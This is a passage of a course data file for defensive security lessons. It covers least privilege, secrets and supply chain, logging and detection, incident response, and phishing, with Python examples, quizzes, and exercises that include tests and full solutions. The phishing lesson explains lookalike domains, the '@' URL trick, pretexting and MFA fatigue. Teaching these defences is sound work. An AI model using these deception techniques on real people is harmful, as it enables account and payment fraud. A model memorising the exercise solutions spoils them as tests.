          'Access only grows unless someone removes it: people change jobs and keep old rights, and test keys are never deleted. This is called privilege creep. Review access on a schedule, remove roles and keys that have not been used for months (AWS shows when a key or permission was last used, and IAM Access Analyzer suggests narrower policies), and alert on every use of the root account. For rare admin work, give **just-in-time** access: approved, logged and removed after a few hours.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**AWS** writes policies as JSON with actions like `s3:GetObject` and resource ARNs. **Google Cloud** binds a role (for example `roles/storage.objectViewer`) to a principal on a project or bucket. **Azure** uses role assignments at a scope (subscription, resource group, resource). **Kubernetes** has its own RBAC with Role and RoleBinding objects. The names differ, but all of them deny by default and grant permissions through roles.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“A developer asks for admin rights on production to debug an issue. What do you do?” Do not give permanent admin. Find what they actually need, often read-only access to logs and metrics. If they really need to change something, give time-limited access through an approval step, log everything they do, and remove it automatically afterwards.',
      },
      {
        type: 'exercise',
        id: 'is-allowed',
        title: 'Evaluate a policy',
        prompt: 'Each statement is `(effect, action_pattern, resource_pattern)`. Return `True` only if some Allow statement matches both `action` and `resource` and **no** Deny statement matches. Use `fnmatch` for the patterns.',
        starter: `from fnmatch import fnmatch

def is_allowed(statements, action, resource):
    # your code here
    pass`,
        tests: `P = [("Allow", "s3:Get*", "reports/*"), ("Deny", "*", "reports/secret/*"), ("Allow", "logs:*", "*")]
assert is_allowed(P, "s3:GetObject", "reports/a.csv") is True
assert is_allowed(P, "s3:PutObject", "reports/a.csv") is False
assert is_allowed(P, "s3:GetObject", "reports/secret/b.csv") is False
assert is_allowed(P, "logs:PutLogEvents", "app") is True
assert is_allowed([], "s3:GetObject", "reports/a.csv") is False`,
        hint: 'Write a small `matches(s)` check, then return `any(Allow matches) and not any(Deny matches)`.',
        solution: `from fnmatch import fnmatch

def is_allowed(statements, action, resource):
    def matches(s):
        return fnmatch(action, s[1]) and fnmatch(resource, s[2])
    allowed = any(s[0] == "Allow" and matches(s) for s in statements)
    denied = any(s[0] == "Deny" and matches(s) for s in statements)
    return allowed and not denied`,
      },
      {
        type: 'exercise',
        id: 'stale-keys',
        title: 'Find keys to remove',
        prompt: 'Each key is a dict with `id` and `last_used_days` (days since it was last used, or `None` if it was never used). Return the sorted ids of keys that were never used or not used for more than `max_days` days.',
        starter: `def stale_keys(keys, max_days):
    # your code here
    pass`,
        tests: `K = [{"id": "k1", "last_used_days": 3}, {"id": "k2", "last_used_days": None}, {"id": "k3", "last_used_days": 200}, {"id": "k0", "last_used_days": 90}]
assert stale_keys(K, 90) == ["k2", "k3"]
assert stale_keys(K, 1) == ["k0", "k1", "k2", "k3"]
assert stale_keys([], 90) == []`,
        hint: 'Check `k["last_used_days"] is None` first, so you never compare `None` with a number.',
        solution: `def stale_keys(keys, max_days):
    return sorted(k["id"] for k in keys if k["last_used_days"] is None or k["last_used_days"] > max_days)`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'A policy allows s3:* on backups/* and another statement denies s3:DeleteObject on backups/*. Can the role delete a backup?', answer: 'No. An explicit Deny always wins over an Allow.' },
          { question: 'Why are temporary credentials from a role safer than an access key in a config file?', answer: 'They expire on their own, usually within an hour, and the platform hands them over, so there is no long-lived key to leak or forget.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'AWS: Policy evaluation logic', url: 'https://docs.aws.amazon.com/IAM/latest/UserGuide/reference_policies_evaluation-logic.html' },
      { label: 'AWS: Security best practices in IAM', url: 'https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html' },
      { label: 'Google Cloud: IAM overview', url: 'https://cloud.google.com/iam/docs/overview' },
      { label: 'NIST: Role-based access control', url: 'https://csrc.nist.gov/projects/role-based-access-control' },
    ],
  },
  {
    id: 'cyber-secrets-supply-chain',
    title: 'Secrets and supply chain',
    summary:
      'Two quiet ways in: a secret left in code, and a package you trusted. Learn where secrets belong, how leaked keys are found and what to do first, and how attackers poison dependencies through hijacked packages, lookalike names and unpinned versions.',
    minutes: 40,
    videos: [
      { label: 'IBM Technology: Secrets Management', url: 'https://www.youtube.com/watch?v=BqekRTA6VCs' },
      { label: 'Picus Security: XZ Utils Backdoor Explained', url: 'https://www.youtube.com/watch?v=Ei2t5EhL5rM' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Secrets do not belong in code',
          'API keys, database passwords and signing keys are **secrets**. Once committed to git they stay in the history forever, every copy of the repo has them, and bots scan public repos for keys within minutes. Keep secrets out of the code: the platform passes them in as environment variables, or the app reads them at start-up from a [[secrets manager]] (AWS Secrets Manager, Google Secret Manager, HashiCorp Vault), which also controls who can read them and logs every read.',
        ),
      },
      {
        type: 'code',
        id: 'read-env',
        caption: 'The code only names the secret; the value comes from the environment. The first line stands in for the platform. Never log the part with the password.',
        code: `import os

os.environ["DATABASE_URL"] = "postgres://app:s3cret@db.internal:5432/shop"   # done by the platform

url = os.environ.get("DATABASE_URL")
print(url.split("@")[1])                             # db.internal:5432/shop
print(os.environ.get("PAYMENT_API_KEY", "not set"))  # not set`,
      },
      {
        type: 'text',
        md: md(
          '## Finding leaked secrets',
          '[[secret scanning|Secret scanning]] tools (gitleaks, trufflehog, GitHub secret scanning) look for known key formats in code and history. For example, an AWS access key id is 20 characters that start with `AKIA`. When a secret leaks, **revoke and replace it first**, then check the logs for its use, and only then clean the history. Deleting the commit does not help: the key may already be copied.',
        ),
      },
      {
        type: 'code',
        id: 'scan-aws-key',
        caption: 'A very small scanner. Real tools use regular expressions for hundreds of key formats; AKIAIOSFODNN7EXAMPLE is the example key from the AWS docs.',
        code: `def looks_like_aws_key(word):
    return len(word) == 20 and word.startswith("AKIA") and word.isalnum() and word.isupper()

lines = [
    'region = "ap-southeast-1"',
    'key = "AKIAIOSFODNN7EXAMPLE"',
    'note = "AKIA is how AWS access keys start"',
]
for number, line in enumerate(lines, start=1):
    for word in line.replace('"', " ").split():
        if looks_like_aws_key(word):
            print(number, word)   # 2 AKIAIOSFODNN7EXAMPLE`,
      },
      {
        type: 'text',
        md: md(
          '## Your dependencies run as your code',
          'A normal app pulls in hundreds of packages, and each one runs with your app’s permissions. A [[supply chain attack]] goes after that trust: an attacker takes over a maintainer account and publishes a bad version (the npm package event-stream in 2018), spends years earning trust in a project and hides a backdoor (xz utils, CVE-2024-3094), or uploads a package with a name one typo away from a popular one ([[typosquatting]]). OWASP Top 10:2025 lists this as A03, Software Supply Chain Failures.',
        ),
      },
      {
        type: 'code',
        id: 'typosquat',
        caption: 'difflib.get_close_matches finds names that are almost the same. Registries and scanners use checks like this to flag lookalikes.',
        code: `import difflib

POPULAR = ["requests", "numpy", "django", "flask", "urllib3"]

for name in ["reqeusts", "numpy", "djnago", "leftpad"]:
    close = difflib.get_close_matches(name, POPULAR, n=1, cutoff=0.8)
    if close and close[0] != name:
        print(name, "looks like", close[0])
# reqeusts looks like requests
# djnago looks like django`,
      },
      {
        type: 'text',
        md: md(
          '## Defenses for dependencies',
          'Pin exact versions in a [[lock file]] (`package-lock.json`, `poetry.lock`, `uv.lock`) and install from it in CI (`npm ci`), ideally with hashes so a changed file is rejected (`pip install --require-hashes`). Review a new package before adding it: who maintains it, how many people use it, what it runs at install time. Scan for known vulnerabilities (Dependabot, `npm audit`, `pip-audit`) and keep an [[sbom|SBOM]], a list of every component you ship, so you can answer “are we affected?” within minutes when the next big CVE appears.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Go** checks every module against hashes in `go.sum` by default. **Rust** has `Cargo.lock` and **JavaScript** has `package-lock.json` (installed exactly with `npm ci`). **Python** has no single standard: `pip` needs `--require-hashes` with a pinned requirements file, while Poetry and uv write lock files for you. **Java** with Maven has no lock file by default; Gradle can lock versions if you turn it on.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“A developer pushed an AWS key to a public GitHub repo ten minutes ago. What do you do?” Revoke the key right away and give the app a new one. Check CloudTrail for anything the key did since the push. Then remove it from the history, add secret scanning to the repo and to pre-commit, and ask why the app used a long-lived key at all instead of a role.',
      },
      {
        type: 'exercise',
        id: 'mask-secret',
        title: 'Mask a secret before logging',
        prompt: 'Return the secret with every character except the last 4 replaced by `*`. If the secret has 4 characters or fewer, return `"****"` so short secrets are fully hidden.',
        starter: `def mask(secret):
    # your code here
    pass`,
        tests: `assert mask("s3cretpass") == "******pass"
assert mask("AKIAIOSFODNN7EXAMPLE") == "****************MPLE"
assert mask("abcd") == "****"
assert mask("") == "****"`,
        hint: '`"*" * (len(secret) - 4) + secret[-4:]`, after the short-secret check.',
        solution: `def mask(secret):
    if len(secret) <= 4:
        return "****"
    return "*" * (len(secret) - 4) + secret[-4:]`,
      },
      {
        type: 'exercise',
        id: 'unpinned',
        title: 'Find unpinned requirements',
        prompt: 'Given the lines of a `requirements.txt`, return the lines (stripped) that do **not** pin an exact version with `==`. Skip empty lines and comment lines that start with `#`.',
        starter: `def unpinned(lines):
    # your code here
    pass`,
        tests: `R = ["requests==2.32.3", "flask>=3.0", "  numpy  ", "# dev tools", "", "pytest==8.3.4"]
assert unpinned(R) == ["flask>=3.0", "numpy"]
assert unpinned(["a==1", "b==2"]) == []
assert unpinned([]) == []`,
        hint: 'Strip each line first, then skip it if it is empty or starts with `#`.',
        solution: `def unpinned(lines):
    result = []
    for line in lines:
        line = line.strip()
        if line and not line.startswith("#") and "==" not in line:
            result.append(line)
    return result`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'A password was committed and then removed in the next commit. Is it safe now?', answer: 'No. It is still in the git history and in every clone. Rotate the password first, then clean the history.' },
          { question: 'What does a lock file protect you from?', answer: 'From getting a different version than the one you tested, for example a new, malicious release, because installs use exactly the pinned versions (and hashes, if recorded).' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Secrets Management Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html' },
      { label: 'GitHub Docs: About secret scanning', url: 'https://docs.github.com/en/code-security/secret-scanning/introduction/about-secret-scanning' },
      { label: 'OWASP Top 10:2025: A03 Software Supply Chain Failures', url: 'https://owasp.org/Top10/2025/A03_2025-Software_Supply_Chain_Failures/' },
      { label: 'pip: Secure installs (hash-checking mode)', url: 'https://pip.pypa.io/en/stable/topics/secure-installs/' },
    ],
  },
  {
    id: 'cyber-logging-detection',
    title: 'Logging and detection',
    summary:
      'Many breaches are found weeks later, often by someone outside the company. Learn which security events to log and which data never to log, how to write log lines machines can search, how a SIEM turns logs into alerts, and how to keep alerts useful.',
    minutes: 40,
    videos: [
      { label: 'IBM Technology: Cybersecurity Architecture: Detection', url: 'https://www.youtube.com/watch?v=VEu326IZpsc' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## You cannot defend what you cannot see',
          'Prevention always fails somewhere, so you also need to **notice**. Log the events that matter for security: logins (success and failure), password and MFA changes, permission and role changes, admin actions, access denied, input that failed validation, and use or creation of keys. OWASP Top 10:2025 lists missing logs and alerts as A09, Security Logging and Alerting Failures.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## What a good log line has',
          'Each event answers **when** (a UTC timestamp), **who** (user id, source IP), **what** (the event and its result) and **where** (service, request id). Write it as structured JSON so tools can search and count it. Never log passwords, session ids, access tokens, full card numbers or secrets; mask them. Treat values from users as data, so a newline in a username cannot fake a second log line.',
        ),
      },
      {
        type: 'code',
        id: 'structured-log',
        caption: 'One event, one JSON object per line. The fields have fixed names, so a query like event=login AND success=false works.',
        code: `import json

def log_event(time, event, user, ip, success):
    print(json.dumps({"time": time, "event": event, "user": user, "ip": ip, "success": success}))

log_event("2026-12-22T03:15:00Z", "login", "an", "203.0.113.7", False)
# {"time": "2026-12-22T03:15:00Z", "event": "login", "user": "an", "ip": "203.0.113.7", "success": false}`,
      },
      {
        type: 'text',
        md: md(
          '## From logs to alerts',
          'A [[siem|SIEM]] (Splunk, Elastic Security, Microsoft Sentinel, Google Security Operations) collects logs from servers, cloud accounts, apps and laptops in one place and runs **detection rules** over them: five failed logins for one user in five minutes, a login from a new country, the cloud root account used, one user downloading a hundred times more files than usual. Each match becomes an alert for a person to look at.',
        ),
      },
      {
        type: 'code',
        id: 'failed-logins',
        caption: 'A detection rule in a few lines: alert when one user fails five times within five minutes.',
        code: `from collections import defaultdict

events = [  # (minute, user, success)
    (1, "an", False), (2, "an", False), (2, "binh", True),
    (3, "an", False), (4, "an", False), (4, "an", False),
    (30, "binh", False),
]

failures = defaultdict(list)
for minute, user, success in events:
    if not success:
        failures[user].append(minute)
        recent = [m for m in failures[user] if minute - m < 5]
        if len(recent) >= 5:
            print("ALERT", user, "at minute", minute)   # ALERT an at minute 4`,
      },
      {
        type: 'text',
        md: md(
          '## Signals, noise and false positives',
          'Rules can also match known bad things, called [[indicator of compromise|indicators of compromise]] (IoCs): an IP, a domain or a file hash seen in an attack. A [[false positive]] is an alert about something harmless, like a user who forgot a password. Too many of them cause [[alert fatigue]]: people stop reading alerts and miss the real one. Tune rules with real data, give each alert a severity, and attach context (who, what, a link to the logs) so it can be checked in minutes.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Keep logs safe and long enough',
          'Attackers often delete logs to hide their tracks, so ship them right away to a separate system the app servers cannot change, with append-only or write-once storage (an [[audit log]]). Keep them long enough to investigate: incidents are often found months later, and some laws set a minimum. Sync clocks with NTP and use UTC everywhere, so events from different servers line up.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Python** has the `logging` module; libraries like structlog or python-json-logger write JSON. **Go** has `log/slog` in the standard library (Go 1.21). **Java** apps usually use SLF4J with Logback, and **Node.js** apps use pino or winston. In the cloud, the provider logs API calls for you: **AWS CloudTrail**, **Google Cloud Audit Logs**, **Azure Activity Log**.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“What would you log for a login endpoint?” Time in UTC, user id or the username tried, source IP, user agent, success or failure with a reason code, whether MFA was used, and a request id. Never the password, even a wrong one, and never the session token. Then add rules: many failures for one user, many users from one IP, and success right after many failures.',
      },
      {
        type: 'exercise',
        id: 'redact',
        title: 'Redact a log entry',
        prompt: 'Return a **new** dict with the same keys as `entry`, where the value of every key in `SENSITIVE` is replaced with `"[REDACTED]"`. Do not change `entry` itself.',
        starter: `SENSITIVE = {"password", "token", "card_number"}

def redact(entry):
    # your code here
    pass`,
        tests: `e = {"user": "an", "password": "hunter2", "ip": "203.0.113.7"}
assert redact(e) == {"user": "an", "password": "[REDACTED]", "ip": "203.0.113.7"}
assert e["password"] == "hunter2"
assert redact({"token": "abc", "card_number": "4111"}) == {"token": "[REDACTED]", "card_number": "[REDACTED]"}
assert redact({}) == {}`,
        hint: 'A dict comprehension: `{k: ("[REDACTED]" if k in SENSITIVE else v) for k, v in entry.items()}`.',
        solution: `SENSITIVE = {"password", "token", "card_number"}

def redact(entry):
    return {k: ("[REDACTED]" if k in SENSITIVE else v) for k, v in entry.items()}`,
      },
      {
        type: 'exercise',
        id: 'many-failures',
        title: 'Users with many failed logins',
        prompt: 'Each event is `(user, success)`. Return the sorted list of users with at least `limit` failed logins in total.',
        starter: `def many_failures(events, limit):
    # your code here
    pass`,
        tests: `E = [("an", False), ("an", False), ("binh", True), ("an", False), ("chi", False), ("chi", False)]
assert many_failures(E, 3) == ["an"]
assert many_failures(E, 2) == ["an", "chi"]
assert many_failures([("binh", True)], 1) == []`,
        hint: 'Count failures per user with `collections.Counter`, then keep users whose count is `>= limit`.',
        solution: `from collections import Counter

def many_failures(events, limit):
    counts = Counter(user for user, success in events if not success)
    return sorted(user for user, n in counts.items() if n >= limit)`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Why send logs to a separate system instead of keeping them only on the app server?', answer: 'An attacker who takes over the server can delete or change local logs. A separate, append-only store keeps the evidence.' },
          { question: 'Your SIEM sends 500 alerts a day and the team ignores most of them. What is the problem and what do you do?', answer: 'Alert fatigue from too many false positives. Tune or remove noisy rules, add severity and context, and keep only alerts someone should act on.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Logging Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html' },
      { label: 'OWASP Top 10:2025: A09 Security Logging and Alerting Failures', url: 'https://owasp.org/Top10/2025/A09_2025-Security_Logging_and_Alerting_Failures/' },
      { label: 'NIST SP 800-92: Guide to Computer Security Log Management', url: 'https://csrc.nist.gov/pubs/sp/800/92/final' },
    ],
  },
  {
    id: 'cyber-incident-response',
    title: 'Incident response',
    summary:
      'Incidents will happen; what matters is how fast you notice and how calmly you respond. Learn the incident response lifecycle, what to prepare before anything goes wrong, why you contain before you clean, how to build a timeline, and how a blameless postmortem stops the same incident from happening again.',
    minutes: 40,
    videos: [
      { label: 'IBM Technology: Cybersecurity Architecture: Response', url: 'https://www.youtube.com/watch?v=Jk79QJCxPkM' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## A plan made before the incident',
          '[[incident response|Incident response]] is what a team does from the moment something looks wrong until it is fixed and understood. The plan is written **before** the incident, because at 2 a.m. nobody thinks clearly. NIST SP 800-61 describes four phases: preparation; detection and analysis; containment, eradication and recovery; and post-incident activity. Revision 3 (2025) maps the same work to the NIST CSF 2.0 functions, but the four phases are still how most teams explain it.',
        ),
      },
      {
        type: 'diagram',
        caption: 'The incident response lifecycle. Lessons learned feed back into preparation.',
        mermaid: `flowchart TD
  P["Preparation: people, runbooks, logs, backups"] --> D["Detection and analysis: is it real, how bad, since when"]
  D --> C["Containment: stop the spread"]
  C --> E["Eradication: remove the cause"]
  E --> R["Recovery: restore and watch closely"]
  R --> L["Post-incident: blameless postmortem"]
  L --> P`,
      },
      {
        type: 'text',
        md: md(
          '## Preparation',
          'Decide who is on call, who leads an incident and who can make big decisions like taking a service offline. Agree on a channel that still works if email or chat is compromised. Write short [[runbook|runbooks]] for common cases (a leaked key, an account takeover, ransomware), make sure the logs you will need are already collected, test restoring backups, and keep contacts for legal, PR and your cloud provider.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Detect and analyze',
          'First confirm the alert is real and give it a severity. Then find the **scope**: which systems, which accounts, which data, and since when. Write everything into a timeline as you go. Keep evidence: snapshot disks and memory and copy logs before you change anything, because wiping a machine also wipes the clues to how the attacker got in.',
        ),
      },
      {
        type: 'code',
        id: 'timeline',
        caption: 'Events from different log sources, sorted into one timeline. ISO 8601 times in UTC sort correctly as plain strings.',
        code: `events = [
    ("2026-12-20T09:14Z", "cloudtrail", "new access key created for deploy-bot"),
    ("2026-12-20T08:55Z", "github", "deploy-bot token used from 198.51.100.23"),
    ("2026-12-20T09:40Z", "s3", "10,000 files downloaded from backups/"),
]

for time, source, what in sorted(events):
    print(time, source, what)
# 2026-12-20T08:55Z github deploy-bot token used from 198.51.100.23
# 2026-12-20T09:14Z cloudtrail new access key created for deploy-bot
# 2026-12-20T09:40Z s3 10,000 files downloaded from backups/`,
      },
      {
        type: 'text',
        md: md(
          '## Contain, eradicate, recover',
          '[[containment|Containment]] comes first, to stop the damage from growing: isolate infected machines from the network, disable stolen accounts, revoke keys and sessions, block the attacker’s IPs. Then **eradicate**: remove the malware or backdoor and close the hole that let them in. Then **recover**: restore from clean backups, bring services back step by step and watch them closely. If you clean up before you know how they got in, they simply come back the same way.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## After the incident',
          'Write a [[blameless postmortem]]: what happened, the timeline, the root cause, what went well, and action items with owners and dates. Blame the system, not people; if mistakes are punished, people hide them and the next incident is found later. Some laws set deadlines for telling others: under the GDPR, a personal data breach must be reported to the authority within 72 hours of becoming aware of it, where feasible.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**NIST SP 800-61** groups the work into four phases. **SANS** teaches six steps, PICERL: Preparation, Identification, Containment, Eradication, Recovery, Lessons learned. They describe the same work. Many companies also borrow roles from SRE incident management: an **incident commander** who decides, a **communications lead** who updates people, and people who do the technical work.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“At 2 a.m. an alert says a production server is sending a lot of traffic to an unknown IP. Walk me through it.” Confirm it in the flow logs, declare an incident and start a timeline. Contain: isolate the server (a security group that blocks everything except your access), but keep it running and take a disk and memory snapshot for evidence. Revoke any credentials the server had. Find how they got in and what else they touched, then rebuild from a clean image, patch, and write the postmortem.',
      },
      {
        type: 'exercise',
        id: 'severity',
        title: 'Rate an incident',
        prompt: 'An incident is a dict with `data_exposed` (bool), `systems` (int) and `customer_facing` (bool). Return `"SEV1"` if data was exposed or 10 or more systems are affected, otherwise `"SEV2"` if it is customer facing, otherwise `"SEV3"`.',
        starter: `def severity(incident):
    # your code here
    pass`,
        tests: `assert severity({"data_exposed": True, "systems": 1, "customer_facing": False}) == "SEV1"
assert severity({"data_exposed": False, "systems": 12, "customer_facing": False}) == "SEV1"
assert severity({"data_exposed": False, "systems": 2, "customer_facing": True}) == "SEV2"
assert severity({"data_exposed": False, "systems": 1, "customer_facing": False}) == "SEV3"`,
        hint: 'Check the rules from the most serious to the least, and return as soon as one matches.',
        solution: `def severity(incident):
    if incident["data_exposed"] or incident["systems"] >= 10:
        return "SEV1"
    if incident["customer_facing"]:
        return "SEV2"
    return "SEV3"`,
      },
      {
        type: 'exercise',
        id: 'affected-hosts',
        title: 'Find the affected hosts',
        prompt: 'Each event is `(host, destination)`. Return the sorted list of hosts (without duplicates) that contacted any destination in `bad`, the indicators of compromise from the investigation.',
        starter: `def affected_hosts(events, bad):
    # your code here
    pass`,
        tests: `E = [("web-1", "198.51.100.23"), ("web-2", "8.8.8.8"), ("db-1", "198.51.100.23"), ("web-1", "198.51.100.23")]
assert affected_hosts(E, {"198.51.100.23"}) == ["db-1", "web-1"]
assert affected_hosts(E, {"203.0.113.9"}) == []
assert affected_hosts([], {"198.51.100.23"}) == []`,
        hint: 'A set comprehension removes the duplicates; `sorted` turns it into a list.',
        solution: `def affected_hosts(events, bad):
    return sorted({host for host, destination in events if destination in bad})`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Why not wipe and reinstall a hacked server right away?', answer: 'You would destroy the evidence of how the attacker got in and what they did. Contain it, snapshot it, then rebuild.' },
          { question: 'What makes a postmortem “blameless”, and why does it matter?', answer: 'It looks for causes in systems and processes, not in people. Then people report mistakes early instead of hiding them.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'NIST SP 800-61 Rev. 3: Incident Response Recommendations', url: 'https://csrc.nist.gov/pubs/sp/800/61/r3/final' },
      { label: 'Google SRE book: Postmortem Culture', url: 'https://sre.google/sre-book/postmortem-culture/' },
      { label: 'GDPR Art. 33: Notification of a personal data breach', url: 'https://gdpr-info.eu/art-33-gdpr/' },
    ],
  },
  {
    id: 'cyber-social-engineering',
    title: 'Phishing and social engineering',
    summary:
      'The easiest way into a company is often a person, not a server. Learn how phishing and pretexting use urgency and trust, how to read the real domain of a link, how lookalike domains and fake “CEO” emails work, and which defenses actually stop them.',
    minutes: 40,
    videos: [
      { label: 'IBM Technology: Phishing Defenses', url: 'https://www.youtube.com/watch?v=nSGQkE67jcg' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Hacking people instead of computers',
          '[[social engineering|Social engineering]] tricks a person into giving an attacker what they want: a password, an MFA code, a payment, a click on a file. It works by pressing on normal human feelings: **urgency** (“your account closes in 1 hour”), **authority** (“this is the CEO”), **fear**, **helpfulness** and **curiosity**. Verizon’s yearly breach report finds a human element, such as a mistake or a person being tricked, in most breaches.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Phishing and its relatives',
          '[[phishing|Phishing]] is a fake message that gets you to click, log in or open a file. It comes by email, by SMS (smishing) and by phone (vishing). [[spear phishing|Spear phishing]] targets one person with researched details, like a real project name and a real colleague. Warning signs: pressure to act now, a request to skip the normal process, an unexpected attachment, and a link whose real domain is not the one you expect.',
        ),
      },
      {
        type: 'code',
        id: 'is-ours',
        caption: 'Read the domain from the right. bank.example.evil.example belongs to evil.example, whatever the start says.',
        code: `from urllib.parse import urlparse

def is_ours(url):
    host = urlparse(url).hostname
    return host == "bank.example" or host.endswith(".bank.example")

for url in ["https://bank.example/login", "https://login.bank.example/",
            "https://bank.example.evil.example/login", "https://bank-example.com/reset"]:
    print(is_ours(url), urlparse(url).hostname)
# True bank.example
# True login.bank.example
# False bank.example.evil.example
# False bank-example.com`,
      },
      {
        type: 'text',
        md: md(
          '## Lookalike domains',
          'Attackers register [[lookalike domain|lookalike domains]]: `bank-example.com`, `rn` in place of `m`, or letters from another alphabet that look the same. The Cyrillic `а` looks exactly like the Latin `a`, but it is a different character, so the domain is different too. Behind the scenes such names are stored as punycode, starting with `xn--`, and browsers show that form when a name mixes alphabets. Another trick: in `https://bank.example@evil.example/`, everything before `@` is just a user name, and the real host is evil.example.',
        ),
      },
      {
        type: 'code',
        id: 'punycode',
        caption: 'chr(0x430) is the Cyrillic letter а. It looks like a Latin a, but the domain is not the same.',
        code: `fake = "b" + chr(0x430) + "nk.example"   # on screen: bаnk.example

print(fake == "bank.example")  # False
print(fake.isascii())          # False
print(fake.encode("idna"))     # b'xn--bnk-6cd.example'`,
      },
      {
        type: 'text',
        md: md(
          '## Fake bosses and fake suppliers',
          'In [[business email compromise]] (BEC), an email that seems to come from the CEO, a lawyer or a supplier asks for an urgent payment or new bank details. There is often no link or malware at all, so filters miss it, and the FBI counts it among the most costly kinds of internet crime. **Pretexting** is the phone version: a caller pretends to be IT support and asks for your MFA code. The defense is a process: confirm through a second channel you already know, for example by calling the number already on file, never one from the message.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Defenses that work',
          'Technical: publish **SPF**, **DKIM** and **DMARC** for your domain so other servers can reject mail that pretends to be from you, mark mail from outside the company, and scan links and attachments. The strongest one is **phishing-resistant MFA** ([[passkey|passkeys]] or security keys): the key is tied to the real domain, so a fake site gets nothing to replay. People: short, regular training with real examples and a one-click “Report phishing” button. Never punish people who report, even if they clicked.',
        ),
      },
      {
        type: 'code',
        id: 'dmarc',
        caption: 'A DMARC record is a DNS TXT record of tag=value pairs. p is the policy: none (only report), quarantine or reject.',
        code: `record = "v=DMARC1; p=reject; rua=mailto:dmarc@bank.example"

tags = dict(part.strip().split("=", 1) for part in record.split(";"))
print(tags["p"])     # reject
print(tags["rua"])   # mailto:dmarc@bank.example`,
      },
      {
        type: 'callout',
        tone: 'compare',
        md: 'Not all MFA stops phishing. **SMS codes** can be typed into a fake site or stolen by swapping the SIM. **TOTP apps** are better, but a fake site can still ask for the code and use it at once. **Push approvals** can be beaten by sending many requests until a tired user taps “Approve” (MFA fatigue); number matching helps. **Passkeys and security keys** (FIDO2/WebAuthn) check the domain themselves, so they do not work on a lookalike site at all.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“How would you protect the finance team from a fake ‘we changed our bank account’ email?” A process rule: bank details are changed only after a call-back to a number already on file, and big payments need a second approver. Technical support: DMARC on your own domain, an “External” banner on outside mail, and alerts for lookalike domains. And training that shows this exact scam.',
      },
      {
        type: 'exercise',
        id: 'is-our-domain',
        title: 'Is this link ours?',
        prompt: 'Return `True` if the host of `url` is exactly `domain` or a subdomain of it (it ends with `"." + domain`). Use `urlparse(url).hostname`.',
        starter: `from urllib.parse import urlparse

def is_our_domain(url, domain):
    # your code here
    pass`,
        tests: `assert is_our_domain("https://shop.example/cart", "shop.example") is True
assert is_our_domain("https://pay.shop.example/", "shop.example") is True
assert is_our_domain("https://shop.example.evil.example/", "shop.example") is False
assert is_our_domain("https://evilshop.example/", "shop.example") is False
assert is_our_domain("https://shop.example@evil.example/", "shop.example") is False`,
        hint: 'Checking `host.endswith(domain)` is not enough: `evilshop.example` ends with `shop.example` too. Check for the dot.',
        solution: `from urllib.parse import urlparse

def is_our_domain(url, domain):
    host = urlparse(url).hostname
    return host == domain or host.endswith("." + domain)`,
      },
      {
        type: 'exercise',
        id: 'phish-score',
        title: 'Score a suspicious email',
        prompt: 'An email is a dict with `sender_domain`, `reply_to_domain` and `subject`. Add 2 points if the sender domain is not in `TRUSTED`, 2 points if the reply-to domain differs from the sender domain, and 1 point for each word of `URGENT` that appears in the subject (ignore case). Return the score.',
        starter: `TRUSTED = {"bank.example", "partner.example"}
URGENT = ["urgent", "immediately", "suspended", "password"]

def phish_score(email):
    # your code here
    pass`,
        tests: `assert phish_score({"sender_domain": "bank.example", "reply_to_domain": "bank.example", "subject": "Monthly report"}) == 0
assert phish_score({"sender_domain": "bank-example.com", "reply_to_domain": "mail.ru.example", "subject": "URGENT: account suspended"}) == 6
assert phish_score({"sender_domain": "partner.example", "reply_to_domain": "partner.example", "subject": "Reset your password immediately"}) == 2`,
        hint: 'Lower-case the subject once, then `sum(1 for word in URGENT if word in subject)`.',
        solution: `TRUSTED = {"bank.example", "partner.example"}
URGENT = ["urgent", "immediately", "suspended", "password"]

def phish_score(email):
    score = 0
    if email["sender_domain"] not in TRUSTED:
        score += 2
    if email["reply_to_domain"] != email["sender_domain"]:
        score += 2
    subject = email["subject"].lower()
    score += sum(1 for word in URGENT if word in subject)
    return score`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Which site does https://bank.example.secure-login.example/ belong to?', answer: 'secure-login.example. The domain is read from the right; bank.example is only a subdomain name the attacker chose.' },
          { question: 'Why do passkeys stop phishing when SMS codes do not?', answer: 'A passkey is tied to the real domain and the browser will not use it on a lookalike site. An SMS code is just text the user can type into any page.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'NIST glossary: Phishing', url: 'https://csrc.nist.gov/glossary/term/phishing' },
      { label: 'Wikipedia: IDN homograph attack', url: 'https://en.wikipedia.org/wiki/IDN_homograph_attack' },
      { label: 'DMARC.org: Overview', url: 'https://dmarc.org/overview/' },
      { label: 'Wikipedia: Business email compromise', url: 'https://en.wikipedia.org/wiki/Business_email_compromise' },
    ],
  },
  {
    id: 'cyber-malware',
